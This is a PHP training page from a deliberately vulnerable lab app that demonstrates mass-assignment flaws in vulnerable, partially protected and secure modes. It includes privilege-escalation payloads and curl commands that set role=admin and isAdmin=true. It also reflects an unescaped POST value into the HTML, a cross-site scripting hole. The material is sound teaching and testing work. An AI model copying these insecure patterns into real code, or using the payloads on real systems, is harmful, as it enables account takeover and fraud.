<?php
// DVPS - Mass Assignment Lab
session_start();

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $vuln = $_POST['vuln'] ?? 'basic';
    $userData = $_POST['user'] ?? [];

    // Default user structure
    $user = [
        'id' => uniqid(),
        'username' => '',
        'email' => '',
        'role' => 'user', // Sensitive field!
        'isAdmin' => false, // Very sensitive!
        'balance' => 0,
        'created_at' => date('Y-m-d H:i:s')
    ];

    switch($vuln) {
        case 'basic':
            // Vulnerable: Direct assignment
            foreach ($userData as $key => $value) {
                $user[$key] = $value;
            }
            break;

        case 'partial':
            // Partial protection: allowed fields only
            $allowedFields = ['username', 'email', 'balance'];
            foreach ($userData as $key => $value) {
                if (in_array($key, $allowedFields)) {
                    $user[$key] = $value;
                }
            }
            break;

        case 'secure':
            // Secure: explicit assignment with validation
            $user['username'] = filter_var($userData['username'] ?? '', FILTER_SANITIZE_STRING);
            $user['email'] = filter_var($userData['email'] ?? '', FILTER_VALIDATE_EMAIL);
            $user['balance'] = intval($userData['balance'] ?? 0);
            // role and isAdmin are not assigned from user input
            break;
    }

    $_SESSION['last_user'] = $user;
    $message = "User created successfully!";
}
?>
<!DOCTYPE html>
<html>
<head>
    <title>Mass Assignment Lab - DVPS</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="../../style.css">

</head>
<body>
    <div class="container">
        <h1>⚡ Mass Assignment Lab</h1>
        <a href="../index.php">← Back to API Security Labs</a>

        <div class="vuln-type">
            <h3>Vulnerability Type: <?= ucfirst($_POST['vuln'] ?? 'basic') ?> Mass Assignment</h3>
            <p>Mass assignment occurs when user input is directly assigned to object properties without proper filtering</p>
        </div>

        <div>
            <a href="?vuln=basic">Vulnerable</a> |
            <a href="?vuln=partial">Partial Protection</a> |
            <a href="?vuln=secure">Secure</a>
        </div>

        <div class="user-form">
            <h4>Create User Account</h4>
            <form method="POST">
                <input type="hidden" name="vuln" value="<?= $_POST['vuln'] ?? 'basic' ?>">

                <div class="field">
                    <label>Username:</label>
                    <input type="text" name="user[username]" value="<?= htmlspecialchars($_POST['user']['username'] ?? '') ?>">
                </div>

                <div class="field">
                    <label>Email:</label>
                    <input type="email" name="user[email]" value="<?= htmlspecialchars($_POST['user']['email'] ?? '') ?>">
                </div>

                <div class="field">
                    <label>Balance:</label>
                    <input type="number" name="user[balance]" value="<?= htmlspecialchars($_POST['user']['balance'] ?? '0') ?>">
                </div>

                <div class="field sensitive">
                    <label>Role (sensitive):</label>
                    <input type="text" name="user[role]" value="<?= htmlspecialchars($_POST['user']['role'] ?? 'user') ?>">
                    <small>Try changing this to "admin"</small>
                </div>

                <div class="field sensitive">
                    <label>isAdmin (sensitive):</label>
                    <input type="text" name="user[isAdmin]" value="<?= htmlspecialchars($_POST['user']['isAdmin'] ?? 'false') ?>">
                    <small>Try changing this to "true"</small>
                </div>

                <button type="submit">Create User</button>
            </form>
        </div>

        <?php if (isset($message)): ?>
            <div class="result">
                <strong><?= $message ?></strong><br>
                <h4>Created User:</h4>
                <pre><?= htmlspecialchars(json_encode($_SESSION['last_user'], JSON_PRETTY_PRINT)) ?></pre>
            </div>
        <?php endif; ?>

        <div class="vuln-type">
            <h4>Mass Assignment Techniques:</h4>
            <ul>
                <li><strong>Direct Property Injection:</strong> user[role]=admin</li>
                <li><strong>JSON Payload:</strong> {"role":"admin","isAdmin":true}</li>
                <li><strong>Array Manipulation:</strong> user[]=admin&user[]=admin@evil.com</li>
                <li><strong>Parameter Pollution:</strong> role=user&role=admin</li>
                <li><strong>Nested Objects:</strong> user[profile][role]=admin</li>
            </ul>

            <h4>Example Attack Payloads:</h4>
            <textarea style="width: 100%; height: 200px; font-family: monospace;">
# Basic Form Data
user[username]=attacker
user[email]=attacker@evil.com
user[role]=admin
user[isAdmin]=true
user[balance]=999999

# JSON Payload
{
  "user": {
    "username": "attacker",
    "email": "attacker@evil.com",
    "role": "admin",
    "isAdmin": true,
    "balance": 999999
  }
}

# cURL Commands
curl -X POST http://dvps.com/api-security/lab/mass_assignment.php \
  -d "vuln=basic&user[username]=hacker&user[role]=admin&user[isAdmin]=true"

curl -X POST http://dvps.com/api-security/lab/mass_assignment.php \
  -H "Content-Type: application/json" \
  -d '{"vuln":"basic","user":{"username":"hacker","role":"admin","isAdmin":true}}'

# Advanced: Nested objects
user[username]=hacker&user[permissions][role]=admin&user[settings][isAdmin]=true
            </textarea>
        </div>

        <div class="vuln-type">
            <h4>Protection Methods:</h4>
            <ul>
                <li><strong>Whitelist Approach:</strong> Only allow specific fields</li>
                <li><strong>Blacklist Approach:</strong> Block sensitive fields (less secure)</li>
                <li><strong>Explicit Assignment:</strong> Manually assign each field with validation</li>
                <li><strong>Data Transfer Objects:</strong> Use DTOs with defined properties</li>
                <li><strong>Framework Features:</strong> Use built-in protection (Laravel fillable, etc.)</li>
            </ul>
        </div>
    </div>
</body>
</html>
